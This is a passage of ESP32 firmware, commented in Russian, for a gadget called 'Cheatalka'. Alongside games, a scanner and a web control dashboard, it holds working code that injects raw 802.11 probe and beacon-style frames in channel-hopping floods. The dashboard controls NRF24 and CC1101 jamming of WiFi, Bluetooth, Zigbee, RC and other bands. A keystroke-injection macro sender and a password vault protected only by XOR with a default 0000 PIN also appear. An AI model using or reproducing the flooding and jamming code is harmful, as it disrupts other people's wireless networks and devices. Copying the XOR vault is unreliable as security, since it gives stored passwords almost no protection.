    packet[idx++] = 0x01; packet[idx++] = 0x08;
    packet[idx++] = 0x82; packet[idx++] = 0x84;
    packet[idx++] = 0x8B; packet[idx++] = 0x96;
    packet[idx++] = 0x0C; packet[idx++] = 0x12;
    packet[idx++] = 0x18; packet[idx++] = 0x24;
    packet[idx++] = 0x03; packet[idx++] = 0x01;
    packet[idx++] = attackChannel;
    esp_wifi_set_channel(attackChannel, WIFI_SECOND_CHAN_NONE);
    lastAttackErr = esp_wifi_80211_tx(WIFI_IF_STA, packet, idx, true);
    attackPackets++;
    attackChannel = (attackChannel % 13) + 1;
}
void sendProbeFlood() {
    if (!attackRunning) return;
    uint8_t packet[64];
    memset(packet, 0, 64);
    packet[0] = 0x40; packet[1] = 0x00;
    packet[2] = 0x00; packet[3] = 0x00;
    memset(&packet[4], 0xFF, 6);
    for (int i = 10; i < 16; i++) packet[i] = random(0, 256);
    memset(&packet[16], 0xFF, 6);
    packet[22] = 0x00; packet[23] = 0x00;
    int idx = 24;
    packet[idx++] = 0x00;
    int ssidLen = random(0, 8);
    packet[idx++] = ssidLen;
    for (int i = 0; i < ssidLen; i++) packet[idx++] = 'A' + random(0, 26);
    packet[idx++] = 0x01; packet[idx++] = 0x04;
    packet[idx++] = 0x02; packet[idx++] = 0x04;
    packet[idx++] = 0x0B; packet[idx++] = 0x16;
    esp_wifi_set_channel(attackChannel, WIFI_SECOND_CHAN_NONE);
    lastAttackErr = esp_wifi_80211_tx(WIFI_IF_STA, packet, idx, true);
    attackPackets++;
    attackChannel = (attackChannel % 13) + 1;
}

// ==================== СКАНЕР ====================
void processScanResults(int n) {
    wifiNetworkCount = n;
    memset(wifiChannelLoad, 0, sizeof(wifiChannelLoad));
    wifiListCount = 0;
    for (int i = 0; i < n && i < MAX_WIFI; i++) {
        int ch = WiFi.channel(i);
        int rssi = WiFi.RSSI(i);
        if (ch >= 1 && ch <= 13) {
            int w = (rssi > -60) ? 20 : (rssi > -75) ? 12 : 6;
            wifiChannelLoad[ch - 1] = min(100, wifiChannelLoad[ch - 1] + w);
        }
        String s = WiFi.SSID(i);
        int len = s.length();
        if (len > 23) len = 23;
        memcpy(wifiList[wifiListCount].ssid, s.c_str(), len);
        wifiList[wifiListCount].ssid[len] = 0;
        wifiList[wifiListCount].ch = ch;
        wifiList[wifiListCount].rssi = rssi;
        wifiList[wifiListCount].encrypted = (WiFi.encryptionType(i) != WIFI_AUTH_OPEN);
        uint8_t* bssid = WiFi.BSSID(i);
        if (bssid != NULL) memcpy(wifiList[wifiListCount].bssid, bssid, 6);
        wifiListCount++;
    }
    int totalLoad = 0;
    for (int i = 0; i < 13; i++) totalLoad += wifiChannelLoad[i];
    activityHistory[activityIdx] = min(255, totalLoad / 13);
    activityIdx = (activityIdx + 1) % 64;
    needsRedraw = true;
}

static int scanFailCount = 0;
void tickScan(unsigned long now) {
    if (!wifiActive) return;
    if (WiFi.getMode() == WIFI_AP) return;
    int n = WiFi.scanComplete();
    if (n == WIFI_SCAN_FAILED) {
        scanFailCount++;
        if (scanFailCount > 3) {
            wifiDown();
            delay(100);
            wifiUp_STA();
            scanFailCount = 0;
        } else if (now - lastScanStart > 8000) {
            WiFi.scanNetworks(true, false);
            lastScanStart = now;
        }
    } else if (n >= 0) {
        scanFailCount = 0;
        processScanResults(n);
        WiFi.scanDelete();
        if (state == ST_WIFI_SCANNING) {
            WiFi.scanNetworks(true, false);
            lastScanStart = now;
        }
    }
}
int recommendChannel() {
    int bestCh = 1, minLoad = 999;
    int check[] = {0, 5, 10};
    for (int i = 0; i < 3; i++)
        if (wifiChannelLoad[check[i]] < minLoad) {
            minLoad = wifiChannelLoad[check[i]];
            bestCh = check[i] + 1;
        }
    return bestCh;
}

// ==================== НАСТРОЙКИ ====================
void saveSettings() {
    File f = LittleFS.open(SETTINGS_FILE, "w");
    if (!f) return;
    f.printf("%d\n", brightness);
    f.printf("%d\n", useCoprocessor ? 1 : 0);
    f.printf("%u\n", (unsigned)(screenTimeoutMs / 1000));
    f.close();
    settingsDirty = false;
}
void loadSettings() {
    if (!LittleFS.exists(SETTINGS_FILE)) return;
    File f = LittleFS.open(SETTINGS_FILE, "r");
    if (!f) return;
    brightness = f.parseInt();
    int uc = f.parseInt();
    useCoprocessor = (uc != 0);
    int st = f.parseInt();
    if (st > 0) screenTimeoutMs = (uint32_t)st * 1000UL;
    else screenTimeoutMs = 0;
    f.close();
    if (brightness < 0) brightness = 0;
    if (brightness > 255) brightness = 255;
}
void markSettingsDirty() { settingsDirty = true; lastSettingChange = millis(); }

// ==================== РЕКОРДЫ ====================
void loadScores() {
    if (!LittleFS.exists(SCORES_FILE)) return;
    File f = LittleFS.open(SCORES_FILE, "r");
    if (!f) return;
    while (f.available()) {
        String line = f.readStringUntil('\n'); line.trim();
        int c = line.indexOf(':'); if (c < 0) continue;
        String k = line.substring(0, c), v = line.substring(c + 1);
        if (k == "snake") snakeBest = v.toInt();
        else if (k == "react") reactBest = v.toInt();
        else if (k == "flapy") flapyBest = v.toInt();
    }
    f.close();
}
void saveScores() {
    File f = LittleFS.open(SCORES_FILE, "w");
    if (!f) return;
    f.printf("snake:%d\n", snakeBest);
    f.printf("react:%lu\n", reactBest);
    f.printf("flapy:%d\n", flapyBest);
    f.close();
}

// ==================== PIN / VAULT ====================
void loadPin() {
    if (!LittleFS.exists(PIN_FILE)) {
        File f = LittleFS.open(PIN_FILE, "w"); f.print("0000"); f.close();
        vaultPin = "0000"; return;
    }
    File f = LittleFS.open(PIN_FILE, "r");
    vaultPin = f.readStringUntil('\n'); vaultPin.trim(); f.close();
}
bool checkPin(String pin) {
    if (!LittleFS.exists(VAULT_CHECK)) {
        String enc = toHexS(xorStr("VAULT_OK", pin));
        File f = LittleFS.open(VAULT_CHECK, "w"); f.print(enc); f.close();
        return true;
    }
    File f = LittleFS.open(VAULT_CHECK, "r");
    String enc = f.readStringUntil('\n'); enc.trim(); f.close();
    return xorStr(fromHexS(enc), pin) == "VAULT_OK";
}
void loadVault() {
    vaultCount = 0;
    if (!LittleFS.exists(VAULT_FILE)) return;
    File f = LittleFS.open(VAULT_FILE, "r");
    while (f.available() && vaultCount < MAX_PASSWORDS) {
        String line = f.readStringUntil('\n'); line.trim();
        if (line.length() == 0) continue;
        int sep = line.indexOf('|'); if (sep < 0) continue;
        vault[vaultCount].name = fromHexS(line.substring(0, sep));
        vault[vaultCount].pwdHex = line.substring(sep + 1);
        vaultCount++;
    }
    f.close();
}
void saveVault() {
    File f = LittleFS.open(VAULT_FILE, "w");
    if (!f) return;
    for (int i = 0; i < vaultCount; i++)
        f.printf("%s|%s\n", toHexS(vault[i].name).c_str(), vault[i].pwdHex.c_str());
    f.close();
}
String decryptPassword(String hex) { return xorStr(fromHexS(hex), vaultPin); }
void addPassword(String name, String pwd) {
    if (vaultCount >= MAX_PASSWORDS) return;
    vault[vaultCount].name = name;
    vault[vaultCount].pwdHex = toHexS(xorStr(pwd, vaultPin));
    vaultCount++;
    saveVault();
}
void deletePassword(int idx) {
    if (idx < 0 || idx >= vaultCount) return;
    for (int i = idx; i < vaultCount - 1; i++) vault[i] = vault[i + 1];
    vaultCount--;
    saveVault();
}

// ==================== ТАМАГОЧИ ====================
void petSave() {
    File f = LittleFS.open(PET_FILE, "w");
    if (!f) return;
    f.printf("%d\n%d\n%d\n%lu\n%d\n%d\n",
             pet.hunger, pet.happy, pet.energy, pet.ageMin,
             pet.alive ? 1 : 0, pet.sleeping ? 1 : 0);
    f.close();
}
void petInit() {
    if (!LittleFS.exists(PET_FILE)) {
        pet.hunger = 80; pet.happy = 80; pet.energy = 80;
        pet.ageMin = 0; pet.alive = true; pet.sleeping = false;
        petSave();
    } else {
        File f = LittleFS.open(PET_FILE, "r");
        pet.hunger = f.parseInt();
        pet.happy = f.parseInt();
        pet.energy = f.parseInt();
        pet.ageMin = f.parseInt();
        pet.alive = f.parseInt() == 1;
        pet.sleeping = f.parseInt() == 1;
        f.close();
    }
    petLastTick = millis();
    petMenuIdx = 0;
}
void petTick(unsigned long now) {
    if (!pet.alive) return;
    if (now - petLastTick < 60000) return;
    petLastTick = now;
    pet.ageMin++;
    if (pet.sleeping) {
        if (pet.energy < 100) pet.energy++;
        if (random(0, 100) < 15 && pet.hunger > 0) pet.hunger--;
    } else {
        if (pet.hunger > 0) pet.hunger--;
        if (pet.happy > 0 && random(0, 100) < 40) pet.happy--;
        if (pet.energy > 0 && random(0, 100) < 30) pet.energy--;
    }
    if (pet.hunger == 0 && pet.happy == 0) pet.alive = false;
    petSave();
}
void petAction(int action) {
    if (!pet.alive) return;
    if (action == 0) { pet.hunger = min(100, pet.hunger + 25); pet.happy = min(100, pet.happy + 5); }
    else if (action == 1) { pet.happy = min(100, pet.happy + 25); pet.energy = max(0, pet.energy - 15); pet.hunger = max(0, pet.hunger - 5); }
    else if (action == 2) { pet.sleeping = !pet.sleeping; }
    else if (action == 3) { pet.happy = min(100, pet.happy + 15); }
    petSave();
}

// ==================== МАКРОСЫ ====================
void loadMacroList() {
    macroCount = 0;
    if (!LittleFS.exists("/macro")) { LittleFS.mkdir("/macro"); return; }
    File dir = LittleFS.open("/macro");
    if (!dir) return;
    File entry = dir.openNextFile();
    while (entry && macroCount < MAX_MACROS) {
        String name = entry.name();
        int lastSlash = name.lastIndexOf('/');
        if (lastSlash >= 0) name = name.substring(lastSlash + 1);
        if (name.endsWith(".txt") || name.endsWith(".TXT")) macroFiles[macroCount++] = name;
        entry = dir.openNextFile();
    }
    dir.close();
}
void sendMacro(const String& filename) {
    File f = LittleFS.open("/macro/" + filename, "r");
    if (!f) return;
    macroCharsTotal = f.size(); macroCharsSent = 0; macroSending = true;
    while (f.available()) {
        char c = f.read();
        if (c == '\r') continue;
        if (c == '\n') { CH9329_Keyboard.write(KEY_RETURN); delay(40); macroCharsSent++; yield(); continue; }
        CH9329_Keyboard.write(c);
        delay(30);
        macroCharsSent++;
        yield();
    }
    f.close();
    macroSending = false;
}

// ==================== WEB ====================
WebServer server(80);
WiFiServer streamServer(81);
WiFiClient streamClient;
uint8_t streamLastBuf[1024];
bool streamHasLast = false;
unsigned long lastStreamPushMs = 0;
bool webActive = false;
String webSsid = "";
String webPassword = "";
uint32_t webConnectStarted = 0;
#define WEB_WIFI_FILE "/config/web_wifi.txt"

const char DASHBOARD_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="ru"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="theme-color" content="#05080a"><title>Cheatalka // Control</title>
<style>
:root{
  --bg:#05080a;--panel:#0c1218;--panel-hover:#111a22;--line:#1a2a3a;--text:#e8f0f8;
  --muted:#6b8a9a;--acid:#00ff88;--acid-dim:#00cc6e;--acid-glow:#00ff8844;
  --cyan:#00d4ff;--cyan-dim:#00aacc;--orange:#ffaa00;--danger:#ff3355;--purple:#bb86fc;
  --radius:14px;--radius-sm:8px;--shadow:0 8px 32px #00000088;
  --trans:.18s cubic-bezier(.25,.46,.45,.94);
  /* Font system */
  --font-family:'JetBrains Mono','Fira Code','SF Mono','Monospace';
  --font-size-base:18px;
  --font-size-sm:16px;
  --font-size-xs:14px;
  --font-size-lg:20px;
  --font-size-xl:24px;
  --font-size-xxl:32px;
  --line-height:1.6;
}
*{box-sizing:border-box;margin:0;padding:0}
@media(prefers-reduced-motion:reduce){*{animation:none!important;transition:none!important}}
html,body{height:100%}
body{
  margin:0;background:radial-gradient(ellipse 80% 50% at 50% 0%,#0d1820 0%,transparent 60%),var(--bg);
  color:var(--text);font:var(--font-size-base)/var(--line-height) var(--font-family);
  -webkit-font-smoothing:antialiased;min-height:100vh;overflow-x:hidden;
}
.wrap{max-width:1500px;margin:0 auto;padding:28px 20px 40px}
header{display:flex;align-items:center;justify-content:space-between;gap:16px;margin-bottom:32px;padding-bottom:20px;border-bottom:1px solid var(--line)}
.brand{font-weight:800;letter-spacing:.18em;font-size:28px;background:linear-gradient(90deg,var(--text),var(--acid));-webkit-background-clip:text;background-clip:text;-webkit-text-fill-color:transparent}
.brand b{background:linear-gradient(90deg,var(--acid),var(--cyan));-webkit-background-clip:text;background-clip:text;-webkit-text-fill-color:transparent}
.online{display:flex;align-items:center;gap:10px;color:var(--muted);font-size:18px;font-variant-numeric:tabular-nums}
.dot{width:10px;height:10px;border-radius:50%;background:var(--acid);box-shadow:0 0 18px var(--acid),0 0 36px var(--acid-glow);animation:pulse 2s ease-in-out infinite}
@keyframes pulse{0%,100%{opacity:1;transform:scale(1)}50%{opacity:.6;transform:scale(.9)}}

.main-grid{display:grid;grid-template-columns:420px 1fr;gap:24px;align-items:start}
.left-col,.right-col{display:flex;flex-direction:column;gap:24px;min-width:0}
.tiles{display:grid;grid-template-columns:repeat(auto-fill,minmax(130px,1fr));gap:10px}
.note{color:var(--muted);font-size:14px;line-height:1.4}
@media(max-width:1100px){.main-grid{grid-template-columns:1fr}}
@media(max-width:700px){.wrap{padding:20px 14px 32px}header{margin-bottom:24px}.brand{font-size:22px}}

.card{
  background:linear-gradient(160deg,rgba(18,24,32,.98),rgba(10,14,20,.98));
  border:1px solid var(--line);border-radius:var(--radius);padding:24px;
  box-shadow:var(--shadow);transition:transform var(--trans),box-shadow var(--trans),border-color var(--trans);
  position:relative;overflow:hidden;
}
.card::before{content:"";position:absolute;top:0;left:0;right:0;height:1px;background:linear-gradient(90deg,transparent,var(--acid-glow),transparent);opacity:.6}
.card:hover{border-color:var(--acid-dim);box-shadow:0 12px 48px #000000aa,0 0 0 1px var(--acid-glow)}
.card h2{font-size:16px;letter-spacing:.1em;text-transform:uppercase;color:var(--muted);margin:0 0 20px;font-weight:600;display:flex;align-items:center;gap:10px}
.card h2 .icon{font-size:20px;opacity:.8}

.grid{display:grid;grid-template-columns:1fr 1fr;gap:16px}
@media(max-width:700px){.grid{grid-template-columns:1fr}}

.section{margin-top:20px}
.section-title{font-size:14px;letter-spacing:.1em;text-transform:uppercase;color:var(--muted);margin:0 0 12px;font-weight:600}

/* Buttons */
.btn{
  border:1px solid var(--line);background:rgba(20,28,38,.9);color:var(--text);
  border-radius:var(--radius-sm);padding:16px 20px;cursor:pointer;font-size:18px;font-weight:500;
  transition:all var(--trans);display:inline-flex;align-items:center;justify-content:center;gap:8px;
  min-height:56px;touch-action:manipulation;user-select:none;
}
.btn:hover{border-color:var(--acid-dim);background:rgba(0,255,136,.08);transform:translateY(-2px);box-shadow:0 6px 24px var(--acid-glow)}
.btn:active{transform:translateY(0);transition:.05s}
.btn:focus-visible{outline:2px solid var(--acid);outline-offset:2px}
.btn.primary{background:linear-gradient(135deg,var(--acid),var(--acid-dim));border-color:transparent;color:#051008;font-weight:700}
.btn.primary:hover{box-shadow:0 8px 32px var(--acid-glow);background:linear-gradient(135deg,var(--acid-dim),var(--acid))}
.btn.danger{color:var(--danger);border-color:var(--danger)}
.btn.danger:hover{background:rgba(255,51,85,.1);box-shadow:0 6px 24px #ff335544}
.btn.ghost{background:transparent}
.btn.sm{padding:12px 16px;font-size:16px;min-height:48px}
.btn.xs{padding:10px 14px;font-size:16px;min-height:44px}
.btn:disabled{opacity:.4;cursor:not-allowed;transform:none}

/* Inputs */
.input-row{display:flex;flex-direction:column;gap:8px;margin-bottom:18px}
.input-row label{font-size:16px;color:var(--muted);text-transform:uppercase;letter-spacing:.06em}
.input-row input,.input-row select{
  width:100%;background:rgba(8,12,18,.9);border:1px solid var(--line);color:var(--text);
  border-radius:var(--radius-sm);padding:16px 18px;font-size:18px;transition:border-color var(--trans),box-shadow var(--trans);
}
.input-row input:focus,.input-row select:focus{outline:none;border-color:var(--acid);box-shadow:0 0 0 3px var(--acid-glow)}
.input-row input::placeholder{color:var(--muted);opacity:.6}
.range-wrap{display:flex;align-items:center;gap:12px}
.range-wrap input[type=range]{flex:1;accent-color:var(--acid);height:8px;cursor:pointer}
.range-value{min-width:56px;text-align:right;font-variant-numeric:tabular-nums;color:var(--acid);font-weight:600;font-size:18px}

/* D-Pad */
.dpad{display:grid;grid-template-columns:repeat(3,80px);grid-template-rows:repeat(3,80px);gap:12px;justify-content:center;margin:18px auto 28px}
.dpad .btn{width:100%;height:100%;padding:0;border-radius:14px;font-size:26px;display:flex;align-items:center;justify-content:center}
.dpad .btn.enter{background:linear-gradient(135deg,var(--acid),var(--acid-dim));border-color:transparent;color:#051008;font-weight:800;font-size:20px;grid-column:2;grid-row:2}
.dpad .btn.up{grid-column:2}
.dpad .btn.left{grid-column:1;grid-row:2}
.dpad .btn.right{grid-column:3;grid-row:2}
.dpad .btn.down{grid-column:2;grid-row:3}
.dpad .btn.back{grid-column:1;grid-row:3}
.dpad .btn.menu{grid-column:3;grid-row:3}

/* Tabs */
.tabs,.tool-tabs{display:flex;gap:6px;margin-bottom:16px;background:rgba(8,12,18,.6);padding:4px;border-radius:var(--radius-sm);border:1px solid var(--line);position:relative}
.tabs::after{content:"";position:absolute;bottom:0;left:0;right:0;height:2px;background:linear-gradient(90deg,transparent,var(--acid),transparent);opacity:.5}
.tab-btn{flex:1;min-width:0;background:transparent;border:none;color:var(--muted);padding:12px 10px;font-size:16px;font-weight:600;border-radius:8px;cursor:pointer;transition:all var(--trans);white-space:nowrap;position:relative;z-index:1}
.tab-btn:hover{color:var(--text);background:rgba(0,255,136,.06)}
.tab-btn.active{background:linear-gradient(135deg,var(--acid),var(--acid-dim));color:#051008;box-shadow:0 2px 12px var(--acid-glow)}
@media(max-width:600px){.tab-btn{font-size:14px;padding:10px 6px}}

/* Tab Panels - Horizontal Slide Animation */
.tab-panels{position:relative;overflow:hidden}
.tab-panel{position:absolute;top:0;left:0;right:0;bottom:0;opacity:0;visibility:hidden;transform:translateX(30px);transition:transform var(--trans),opacity var(--trans),visibility 0s .2s;will-change:transform,opacity}
.tab-panel.active{position:relative;opacity:1;visibility:visible;transform:translateX(0);transition:transform var(--trans),opacity var(--trans)}
.tab-panel.slide-left{transform:translateX(-30px)}
.tab-panel.slide-right{transform:translateX(30px)}

/* Screens */
.screen-shell{
  background:#020508;border:1px solid #1a3a2a;border-radius:16px;padding:18px;
  display:flex;justify-content:center;box-shadow:inset 0 0 40px #000000cc,0 0 0 1px #1a3a2a;
  position:relative;overflow:hidden;
}
.screen-shell::after{content:"";position:absolute;top:0;left:0;right:0;bottom:0;background:repeating-linear-gradient(0deg,transparent,transparent 2px,rgba(0,0,0,.03) 2px,rgba(0,0,0,.03) 4px);pointer-events:none;opacity:.15}
canvas{width:100%;max-width:800px;aspect-ratio:2/1;image-rendering:pixelated;image-rendering:crisp-edges;filter:drop-shadow(0 0 16px #00ff8833);border-radius:8px;display:block}

/* Waterfall */
.wf-shell{background:#010406;border:1px solid #0d2a1a;border-radius:12px;overflow:hidden;position:relative}
#wf{width:100%;height:240px;display:block;background:#000}

/* Stats */
.stats{display:grid;grid-template-columns:repeat(2,1fr);gap:14px;margin-top:18px}
.stat{background:rgba(6,10,16,.8);border:1px solid var(--line);border-radius:var(--radius-sm);padding:16px 18px;transition:border-color var(--trans)}
.stat:hover{border-color:var(--acid-dim)}
.stat small{display:block;color:var(--muted);font-size:14px;text-transform:uppercase;letter-spacing:.06em;margin-bottom:4px}
.stat b{font-size:18px;font-weight:600;font-variant-numeric:tabular-nums;word-break:break-all}

/* Toast */
#toast{position:fixed;left:50%;bottom:28px;transform:translateX(-50%) translateY(100px);background:linear-gradient(135deg,#0a1a0a,#0d1f0d);color:var(--acid);padding:14px 24px;border-radius:50px;border:1px solid var(--acid-dim);box-shadow:0 12px 48px #000000cc,0 0 24px var(--acid-glow);opacity:0;transition:all .3s cubic-bezier(.25,.46,.45,.94);pointer-events:none;z-index:1000;font-weight:600;white-space:nowrap}
#toast.show{opacity:1;transform:translateX(-50%) translateY(0)}

/* Scrollbar */
::-webkit-scrollbar{width:8px;height:8px}::-webkit-scrollbar-track{background:transparent}::-webkit-scrollbar-thumb{background:var(--line);border-radius:4px;border:2px solid transparent;background-clip:content-box}::-webkit-scrollbar-thumb:hover{background:var(--acid-dim)}

/* IR Remote Styles */
.ir-brand-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(140px,1fr));gap:12px}
.ir-brand-btn{background:rgba(15,20,28,.9);border:1px solid var(--line);border-radius:12px;padding:18px 12px;text-align:center;cursor:pointer;transition:all var(--trans);color:var(--text)}
.ir-brand-btn:hover{border-color:var(--acid-dim);background:rgba(0,255,136,.08);transform:translateY(-2px)}
.ir-brand-btn.active{border-color:var(--acid);background:rgba(0,255,136,.12);box-shadow:0 0 0 1px var(--acid)}
.ir-brand-btn .name{font-weight:600;font-size:16px;margin-bottom:4px}
.ir-brand-btn .count{font-size:14px;color:var(--muted)}

.ir-keys-grid{display:grid;grid-template-columns:repeat(4,1fr);gap:10px}
.ir-key{background:rgba(15,20,28,.9);border:1px solid var(--line);border-radius:12px;padding:18px 10px;text-align:center;cursor:pointer;transition:all var(--trans);color:var(--text);font-size:16px;font-weight:500}
.ir-key:hover{border-color:var(--acid-dim);background:rgba(0,255,136,.08);transform:translateY(-1px)}
.ir-key:active{transform:scale(.96)}
.ir-key.primary{background:linear-gradient(135deg,rgba(0,255,136,.15),rgba(0,204,110,.15));border-color:var(--acid-dim);color:var(--acid);font-weight:700}
.ir-key.danger{color:var(--danger);border-color:var(--danger)}
.ir-key.danger:hover{background:rgba(255,51,85,.1)}
.ir-key-row{display:contents}
.ir-key-row.special .ir-key{grid-column:span 2}

/* CC1101 Styles */
.cc-mode-badge{display:inline-flex;align-items:center;gap:8px;padding:6px 14px;border-radius:24px;font-size:var(--font-size-sm);font-weight:700;text-transform:uppercase;letter-spacing:.05em}
.cc-mode-badge.rx{background:rgba(0,212,255,.15);color:var(--cyan);border:1px solid var(--cyan-dim)}
.cc-mode-badge.tx{background:rgba(255,170,0,.15);color:var(--orange);border:1px solid #cc8800}
.cc-mode-badge.jam{background:rgba(255,51,85,.15);color:var(--danger);border:1px solid #cc2244}
.cc-mode-badge.spec{background:rgba(187,134,252,.15);color:var(--purple);border:1px solid #9966cc}
.cc-mode-badge.scan{background:rgba(0,255,136,.15);color:var(--acid);border:1px solid var(--acid-dim)}
.cc-mode-badge.idle{background:rgba(107,138,154,.15);color:var(--muted);border:1px solid #3a4a5a}

.freq-display{font-family:'JetBrains Mono','Fira Code',monospace;font-size:var(--font-size-xxl);font-weight:700;color:var(--text);letter-spacing:-.02em}
.freq-unit{font-size:var(--font-size-lg);color:var(--muted);font-weight:500;margin-left:4px}
.freq-controls{display:flex;gap:10px;flex-wrap:wrap}
.freq-btn{width:52px;height:52px;border-radius:12px;background:rgba(15,20,28,.9);border:1px solid var(--line);color:var(--text);font-size:var(--font-size-lg);cursor:pointer;transition:all var(--trans);display:flex;align-items:center;justify-content:center}
.freq-btn:hover{border-color:var(--acid-dim);background:rgba(0,255,136,.08)}
.freq-btn:active{transform:scale(.94)}

.slider-wrap{display:flex;align-items:center;gap:14px}
.slider-wrap input[type=range]{flex:1;height:8px;accent-color:var(--acid);cursor:pointer}
.slider-label{min-width:100px;font-size:var(--font-size-sm);color:var(--muted);text-align:right}
.slider-value{min-width:60px;font-variant-numeric:tabular-nums;color:var(--acid);font-weight:600;font-size:var(--font-size-lg)}

.capture-list{max-height:320px;overflow-y:auto;padding-right:4px}
.capture-item{background:rgba(15,20,28,.7);border:1px solid var(--line);border-radius:10px;padding:12px 14px;margin-bottom:10px;display:flex;align-items:center;justify-content:space-between;gap:14px;transition:all var(--trans);cursor:pointer}
.capture-item:hover{border-color:var(--acid-dim);background:rgba(0,255,136,.05);transform:translateX(4px)}
.capture-item .info{flex:1;min-width:0}
.capture-item .freq{font-family:monospace;font-size:var(--font-size-sm);font-weight:600;color:var(--acid)}
.capture-item .meta{font-size:var(--font-size-sm);color:var(--muted);margin-top:2px;display:flex;gap:14px;flex-wrap:wrap}
.capture-item .actions{display:flex;gap:8px;flex-shrink:0}
.capture-item .btn.xs{padding:8px 12px;font-size:var(--font-size-sm)}

.footer-links{display:flex;gap:24px;margin-top:36px;padding-top:24px;border-top:1px solid var(--line);color:var(--muted);font-size:16px;flex-wrap:wrap;justify-content:center}
.footer-links a{color:var(--cyan);text-decoration:none;transition:color var(--trans)}
.footer-links a:hover{color:var(--acid)}

.tooltip{position:relative}
.tooltip:hover::after{content:attr(data-tip);position:absolute;bottom:120%;left:50%;transform:translateX(-50%);background:#0a1018;border:1px solid var(--acid-dim);color:var(--acid);padding:10px 16px;border-radius:8px;font-size:14px;white-space:nowrap;z-index:100;box-shadow:0 8px 24px #000000cc}
.tooltip:hover::before{content:"";position:absolute;bottom:112%;left:50%;transform:translateX(-50%);border:6px solid transparent;border-top-color:#0a1018;z-index:100}

/* Animations */
@keyframes fadeIn{from{opacity:0;transform:translateY(8px)}to{opacity:1;transform:translateY(0)}}
@keyframes slideIn{from{opacity:0;transform:translateX(-12px)}to{opacity:1;transform:translateX(0)}}
.card,.section{animation:fadeIn .3s var(--trans) both}
.section:nth-child(1){animation-delay:.05s}.section:nth-child(2){animation-delay:.1s}.section:nth-child(3){animation-delay:.15s}.section:nth-child(4){animation-delay:.2s}
@media(prefers-reduced-motion:reduce){.card,.section{animation:none;opacity:1}}

/* Loading skeleton */
.skeleton{background:linear-gradient(90deg,rgba(255,255,255,.02) 25%,rgba(255,255,255,.06) 50%,rgba(255,255,255,.02) 75%);background-size:200% 100%;animation:shimmer 1.5s infinite;border-radius:8px}
@keyframes shimmer{0%{background-position:200% 0}100%{background-position:-200% 0}}
</style></head><body><main class="wrap">
<header><div class="brand">CHEATALKA <b>// CONTROL</b></div><div class="online"><i class="dot"></i><span id="conn">подключение…</span></div></header>
<div class="main-grid">
  <!-- LEFT COLUMN -->
  <div class="left-col">
    <section class="card"><h2><span class="icon">🖥</span>Живой экран <span class="badge" style="font-size:var(--font-size-sm);padding:4px 10px;border-radius:24px;background:rgba(0,255,136,.15);color:var(--acid);border:1px solid var(--acid-dim);margin-left:10px">128×64 @ ×4</span></h2>
      <div class="screen-shell"><canvas id="oled" width="128" height="64"></canvas></div>
      <div class="stats"><div class="stat"><small>Состояние</small><b id="state">—</b></div><div class="stat"><small>IP адрес</small><b id="ip">—</b></div><div class="stat"><small>RAM</small><b id="heap">—</b></div><div class="stat"><small>AP</small><b id="apip">192.168.4.1</b></div></div>
    </section>

    <section class="card"><h2><span class="icon">🎮</span>Удалённые кнопки</h2>
      <div class="dpad">
        <button class="btn up" data-key="up">▲</button>
        <button class="btn left" data-key="back">BACK</button>
        <button class="btn enter" data-key="enter">OK</button>
        <button class="btn right" data-key="down">▼</button>
        <button class="btn back" data-key="menu">MENU</button>
        <button class="btn down" data-key="down">▼</button>
      </div>
      <div class="grid" style="margin-top:8px"><button class="btn primary" data-key="enter" style="width:100%">ENTER</button><button class="btn" data-key="back" style="width:100%">Назад</button></div>
      <p class="note" style="margin-top:12px">Кнопки управляют прошивкой напрямую. Экран обновляется автоматически.</p>
      <div class="input-row" style="margin-top:16px"><label>Яркость <span id="brightText">—</span></label><div class="range-wrap"><input id="brightness" type="range" min="0" max="255" step="5"><span class="range-value" id="brightVal">—</span></div></div>
    </section>

    <section class="card section"><h2><span class="icon">🎨</span>Визуальные сцены</h2>
      <div class="tiles" id="visualTiles"></div>
    </section>

    <section class="card section"><h2><span class="icon">🎲</span>Игры и питомец</h2>
      <div class="tiles" id="gameTiles"></div>
    </section>
  </div>

  <!-- RIGHT COLUMN -->
  <div class="right-col">
    <!-- NRF24 -->
    <section class="card"><h2><span class="icon">📡</span>NRF24 · Спектр</h2>
      <div class="wf-shell"><canvas id="wf" width="128" height="64"></canvas></div>
      <div class="stats" style="margin:14px 0"><div class="stat"><small>Модуль</small><b id="nrf">—</b></div><div class="stat"><small>Пик</small><b id="channel">—</b></div></div>
      <div class="input-row"><label>Режим джаммера</label><select id="jamMode"><option value="0">Test</option><option value="1">WiFi</option><option value="2">BLE</option><option value="3">BLE Adv</option><option value="4" selected>BT Classic</option><option value="5">USB</option><option value="6">Video</option><option value="7">RC</option><option value="8">Zigbee</option><option value="9">Full</option></select></div>
      <div class="grid" style="margin-top:10px"><button class="btn primary" id="jamStart">▶ Старт</button><button class="btn danger" data-action="nrfstop">■ Стоп</button></div>
    </section>

    <!-- IR REMOTE -->
    <section class="card section" id="irSection">
      <h2><span class="icon">📱</span>IR Remote</h2>
      <div class="tabs tool-tabs" id="irTabs">
        <button class="tab-btn active" data-tab="brands">Бренды</button>
        <button class="tab-btn" data-tab="favorites">⭐ Избранное</button>
        <button class="tab-btn" data-tab="codes">Коды</button>
      </div>

      <div class="tab-panels">
        <div class="tab-panel active" id="tab-brands">
          <div id="irCats" style="display:flex;gap:6px;flex-wrap:wrap;margin-bottom:12px"></div>
          <div class="ir-brand-grid" id="irBrands"></div>
        </div>

        <div class="tab-panel" id="tab-favorites">
          <p style="color:var(--muted);font-size:var(--font-size-sm);text-align:center;padding:20px">Добавьте коды в избранное (долгое нажатие на кнопке)</p>
        </div>

        <div class="tab-panel" id="tab-codes">
          <div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:16px">
            <h3 style="font-size:var(--font-size-lg);font-weight:600" id="irCurrentBrand">Бренд</h3>
            <button class="btn ghost sm" id="irBackBtn">← Назад</button>
          </div>
          <div class="ir-keys-grid" id="irKeys"></div>
        </div>
      </div>
    </section>

    <!-- CC1101 -->
    <section class="card section" id="ccSection">
      <h2><span class="icon">📻</span>CC1101 <span class="cc-mode-badge idle" id="ccModeBadge">IDLE</span></h2>

      <div class="tabs tool-tabs" id="ccTabs">
        <button class="tab-btn active" data-tab="dashboard">Дашборд</button>
        <button class="tab-btn" data-tab="spectrum">Спектр</button>
        <button class="tab-btn" data-tab="captures">Захваты</button>
      </div>

      <div class="tab-panels">
